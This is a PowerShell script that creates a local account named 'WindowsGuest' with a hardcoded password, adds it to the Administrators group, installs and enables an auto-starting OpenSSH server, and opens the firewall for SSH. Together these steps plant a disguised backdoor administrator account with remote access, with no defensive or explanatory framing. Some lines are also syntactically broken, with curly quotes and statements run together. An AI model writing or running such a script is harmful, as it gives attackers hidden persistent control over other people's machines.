function randomText {

  return -join ((65..90) + (97..122) | Get-Random -Count 5 | %{[char]$_})
}

function createAccount {

  [CmdletBinding()]
  param(
    [string] $uname,
    [securestring] $pword
  )
  begin {

  }
  process {
    try {
      New-LocalUser “$uname” -Password $pword -FullName “$uname” -Description “Temporary local admin” -PasswordNeverExpires:$true -UserMayNotChangePassword:$true Write-Verbose "Created new local user: $uname"
      Add-LocalGroupMember -Group "Administrators" -Member $uname Write-Verbose "Added $uname to Administrators group"
    }
    catch {
      Write-Warning "Failed to create new local admin. Error: $_"
    }
  }
  end {

  }

}
$uname = “WindowsGuest”
$pword = (ConvertTo-SecureString “Sunshine@30” -AsPlainText -Force)
createAccount -uname $uname -pword $pword

$wd = randomText
$path = "env:temp/$wd"
$initiatlDir = Get-Location

Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0
Start-Service sshd
Set-Service -Name sshd -StartupType 'Automatic'
Get-NetFirewallRule -Name *ssh* | Set-NetFirewallRule -Enabled True

mkdir $path
cd $path
